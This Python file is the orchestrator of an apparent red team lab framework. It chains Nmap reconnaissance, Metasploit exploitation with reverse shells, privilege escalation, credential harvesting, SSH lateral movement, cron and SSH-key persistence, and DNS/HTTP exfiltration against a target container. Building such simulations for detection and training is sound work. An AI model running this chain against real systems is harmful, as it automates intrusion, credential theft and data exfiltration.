"""
attack/orchestrator.py
=======================
Attack Chain Orchestrator

Single entry point for the full red team simulation. run_full_chain()
wires all attack phases together in kill-chain order:

  Recon → Exploitation → Post-Exploitation → Exfiltration

The orchestrator also manages:
  - PCAP capture start/stop (wraps the detection layer)
  - Structured result collection for the timeline engine
  - Graceful fallback if any phase fails

This is what a professional red team automation framework looks like:
each module is independently testable, but this orchestrator provides
the end-to-end wiring.
"""

from __future__ import annotations

import os
from dataclasses import dataclass, field
from typing import Optional

from loguru import logger
from rich.console import Console
from rich.progress import Progress, SpinnerColumn, TextColumn, TimeElapsedColumn

from attack.01_recon.nmap_scanner import NmapScanner, ReconResult
from attack.01_recon.service_enumerator import ServiceEnumerator
from attack.01_recon.vuln_mapper import VulnMapper, VulnMapResult
from attack.02_exploitation.msf_client import MetasploitClient
from attack.02_exploitation.exploit_selector import ExploitSelector
from attack.02_exploitation.session_manager import SessionManager
from attack.03_post_exploitation.privesc import PrivescModule
from attack.03_post_exploitation.lateral_movement import LateralMovementModule
from attack.03_post_exploitation.persistence import PersistenceModule
from attack.03_post_exploitation.exfiltration import ExfiltrationModule
from attack.mitre_tagger import AttackEventLog

console = Console()


@dataclass
class ChainResult:
    """Aggregated result of the full attack chain run."""
    target: str
    recon: Optional[ReconResult] = None
    vuln_map: Optional[VulnMapResult] = None
    session_id: Optional[int] = None
    privesc_success: bool = False
    privesc_method: str = ""
    credentials_harvested: int = 0
    hosts_pivoted: list[str] = field(default_factory=list)
    persistence_methods: list[str] = field(default_factory=list)
    dns_exfil_bytes: int = 0
    http_exfil_bytes: int = 0
    total_events: int = 0
    success: bool = False


def run_full_chain(
    target: str,
    attacker_ip: str,
    msf_host: str = "127.0.0.1",
    msf_port: int = 55553,
    msf_pass: Optional[str] = None,
) -> ChainResult:
    """
    Execute the complete attack kill chain against target.
    Returns a ChainResult summarizing all outcomes for the timeline engine.

    Args:
        target:      IP address of the vulnerable target container
        attacker_ip: IP address of this attacker container (for reverse shells)
        msf_host:    Host where msfrpcd is listening
        msf_port:    Port for msfrpcd
        msf_pass:    msfrpcd authentication password
    """
    result = ChainResult(target=target)
    AttackEventLog.clear()

    msf_pass = msf_pass or os.environ.get("MSF_RPC_PASS", "changeme_msf")

    with Progress(
        SpinnerColumn(),
        TextColumn("[progress.description]{task.description}"),
        TimeElapsedColumn(),
        console=console,
    ) as progress:

        # =============================================================
        # PHASE 1: RECONNAISSANCE
        # =============================================================
        task = progress.add_task("[cyan]Phase 1: Reconnaissance (Nmap)...", total=None)
        try:
            scanner = NmapScanner(target)
            recon = scanner.run()
            if not recon:
                logger.error(f"[chain] Target {target} unreachable. Aborting.")
                return result

            enumerator = ServiceEnumerator(recon)
            recon = enumerator.enumerate_all()

            mapper = VulnMapper(recon)
            vuln_map = mapper.map()

            result.recon = recon
            result.vuln_map = vuln_map
            progress.update(task, description=f"[green]Phase 1 complete: {len(recon.open_ports)} ports, {len(vuln_map.matches)} vulns")
        except Exception as e:
            logger.error(f"[chain] Recon failed: {e}")
            return result

        if not vuln_map.best_match:
            logger.warning("[chain] No exploitable vulnerabilities found. Stopping chain.")
            return result

        # =============================================================
        # PHASE 2: EXPLOITATION
        # =============================================================
        task = progress.add_task("[red]Phase 2: Exploitation (Metasploit)...", total=None)
        session_mgr = SessionManager()

        try:
            msf = MetasploitClient(host=msf_host, port=msf_port, password=msf_pass)
            msf.connect()

            selector = ExploitSelector(vuln_map, attacker_ip)
            plan = selector.build_plan()

            session_id = None
            for attempt in plan.attempts:
                logger.info(f"[chain] Trying exploit #{attempt.rank}: {attempt.vuln.msf_module}")
                session_id = msf.run_exploit(
                    module_path=attempt.vuln.msf_module,
                    options=attempt.options,
                    payload=attempt.vuln.payload,
                    payload_options=attempt.payload_options,
                    timeout=45,
                )
                if session_id is not None:
                    session_mgr.register(
                        session_id=session_id,
                        session_type="shell",
                        target_ip=target,
                        target_port=attempt.vuln.port,
                        attacker_ip=attacker_ip,
                        msf_module=attempt.vuln.msf_module,
                        technique_id=attempt.vuln.cve,
                    )
                    break

            result.session_id = session_id
            if session_id is None:
                logger.error("[chain] All exploit attempts failed. Stopping chain.")
                return result

            progress.update(task, description=f"[green]Phase 2 complete: Shell on session {session_id}")
        except Exception as e:
            logger.error(f"[chain] Exploitation failed: {e}")
            return result

        # =============================================================
        # PHASE 3: POST-EXPLOITATION
        # =============================================================
        task = progress.add_task("[yellow]Phase 3: Post-Exploitation...", total=None)
        try:
            # Privilege escalation
            privesc = PrivescModule(msf, session_mgr, session_id)
            privesc_result = privesc.run()
            result.privesc_success = privesc_result.success
            result.privesc_method = privesc_result.method

            # Credential harvesting + lateral movement
            lateral = LateralMovementModule(msf, session_mgr, session_id)
            creds = lateral.harvest_credentials()
            lat_result = lateral.pivot_ssh(creds)
            result.credentials_harvested = len(creds)
            result.hosts_pivoted = lat_result.hosts_pivoted_to

            # Persistence
            persist = PersistenceModule(msf, session_mgr, session_id)
            persist_result = persist.run()
            if persist_result.cron_installed:
                result.persistence_methods.append("cron")
            if persist_result.ssh_key_installed:
                result.persistence_methods.append("ssh_authorized_key")

            progress.update(task, description="[green]Phase 3 complete: privesc, creds, persistence")
        except Exception as e:
            logger.warning(f"[chain] Post-exploitation partial failure: {e}")

        # =============================================================
        # PHASE 4: EXFILTRATION
        # =============================================================
        task = progress.add_task("[magenta]Phase 4: Exfiltration...", total=None)
        try:
            exfil = ExfiltrationModule(msf, session_mgr, session_id)
            exfil_result = exfil.run()
            result.dns_exfil_bytes = exfil_result.dns_exfil_bytes
            result.http_exfil_bytes = exfil_result.http_exfil_bytes
            progress.update(task, description=f"[green]Phase 4 complete: {exfil_result.dns_exfil_bytes + exfil_result.http_exfil_bytes} bytes exfiltrated")
        except Exception as e:
            logger.warning(f"[chain] Exfiltration partial failure: {e}")

    result.total_events = len(AttackEventLog.all_events())
    result.success = result.session_id is not None
    console.print(f"\n[bold green]Attack chain complete![/bold green] {result.total_events} events logged.")
    return result
